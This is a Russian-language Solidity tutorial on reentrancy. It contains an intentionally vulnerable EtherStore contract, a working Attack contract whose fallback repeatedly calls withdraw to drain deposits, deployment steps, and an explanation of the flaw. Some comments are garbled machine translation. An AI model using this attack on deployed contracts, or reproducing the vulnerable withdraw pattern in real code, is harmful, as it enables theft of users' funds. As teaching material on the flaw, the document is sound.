```solidity
// SPDX-License-Identifier: MIT
// compiler version must be greater than or equal to 0.8.20 and less than 0.9.0
pragma solidity ^0.8.23;
/* EtherStore - это контракт, в котором вы можете пополнять и выводить ETH.
Этот контракт уязвим для атаки повторного входа.
Давайте разберемся, почему.

1. Разверните EtherStore
2. Внесите по 1 эфиру со счета 1 (Алиса) и счета 2 (Боб) в EtherStore
3. Развернуть атаку с адресом EtherStore
4. Вызовите Attack.attack, отправив 1 эфир (используя Аккаунт 3 (Ева)).
 Вы получите обратно 3 эфира (2 эфира, украденные у Алисы и Боба,
 плюс 1 эфир, отправленный из этого контракта).

Что случилось?
Ранее атаке удалось вызвать EtherStore.withdraw несколько раз
EtherStore.withdraw завершил выполнение.

Вот как назывались функции
- Атака.атака
- EtherStore.депозит
- EtherStore.вывести
- Запасной вариант атаки (получает 1 Эфир)
- EtherStore.вывести
- Attack.fallback (получает 1 Эфир)
- EtherStore.вывести
- Резервная атака (получает 1 Эфир) */
contract EtherStore {
    mapping (address => uint) public  balances;
    function deposit() public  payable {
        balances[msg.sender] += msg.value;
    }
    function withdraw() public {
        uint bal = balances[msg.sender];
        require(bal > 0);
        (bool sent, ) = msg.sender.call{value: bal}("");
        require(sent, "Failed to send Ether");
        balances[msg.sender] = 0;
    }
    //вспомогательная функция для проверки баланса этого контракта 
    function getBalance() public view returns (uint){
        return address(this).balance;
    }
}
contract Attack {
    EtherStore public etherStore;
    uint256 constant public AMOUNT = 1 ether;
    constructor(address _etherStoreAddress){
        etherStore = EtherStore(_etherStoreAddress);
    }
    //fallback вызывается когда etherstore отправляет ether в этот контракт 
    fallback() external payable { 
        if (address(etherStore).balance >= AMOUNT){
            etherStore.withdraw();
        }
    }
    function attack() external payable {
        require(msg.value >= AMOUNT);
        etherStore.deposit{value: AMOUNT}();
        etherStore.withdraw();
    }
    //вспомогательная функция для проверки баланса этого контракта 
    function getBalance() public view returns (uint) {
        return address(this).balance;
    }
}
```
Этот код представляет собой пример контрактов на языке Solidity, используемых для демонстрации уязвимости повторного входа (reentrancy) в смарт-контрактах на платформе Ethereum.

Контракт "EtherStore" представляет собой простое хранилище эфиров, где пользователи могут вносить и выводить средства. Он содержит функции:

- `deposit()`: функция для внесения эфиров на счет отправителя (msg.sender).
- `withdraw()`: функция для вывода эфиров со счета отправителя. Она проверяет баланс отправителя и отправляет ему все доступные средства.

Контракт "Attack" представляет собой контракт-атакующий, который использует уязвимость повторного входа для кражи эфиров из контракта "EtherStore". Он содержит функции:

- `fallback()`: вспомогательная функция, которая вызывается, когда контракт "EtherStore" отправляет эфиры в этот контракт. Если баланс контракта "EtherStore" больше или равен заданной сумме (AMOUNT), то функция вызывает `etherStore.withdraw()`, чтобы попытаться совершить вывод эфиров из контракта "EtherStore".
- `attack()`: основная функция атаки, которая вносит заданную сумму (AMOUNT) на счет контракта "EtherStore" с помощью `etherStore.deposit()`, а затем вызывает `etherStore.withdraw()`, чтобы попытаться многократно совершить вывод и получить доступные эфиры.

Уязвимость в этом коде заключается в том, что функция `withdraw()` в контракте "EtherStore" вызывается до обновления баланса отправителя. Это означает, что если контракт "EtherStore" отправляет эфиры в другой контракт (например, контракт "Attack"), то функция `fallback()` в контракте "Attack" может снова вызвать `etherStore.withdraw()` до того, как баланс отправителя будет обнулен. Таким образом, контракт "Attack" может многократно вызывать функцию `withdraw()` и получать доступные эфиры, несмотря на то, что баланс отправителя должен быть обнулен после каждого вызова.

Этот код служит для иллюстрации уязвимости повторного входа и помогает понять, почему важно обеспечить правильное обновление состояния контракта перед выполнением внешних вызовов или отправкой эфиров.
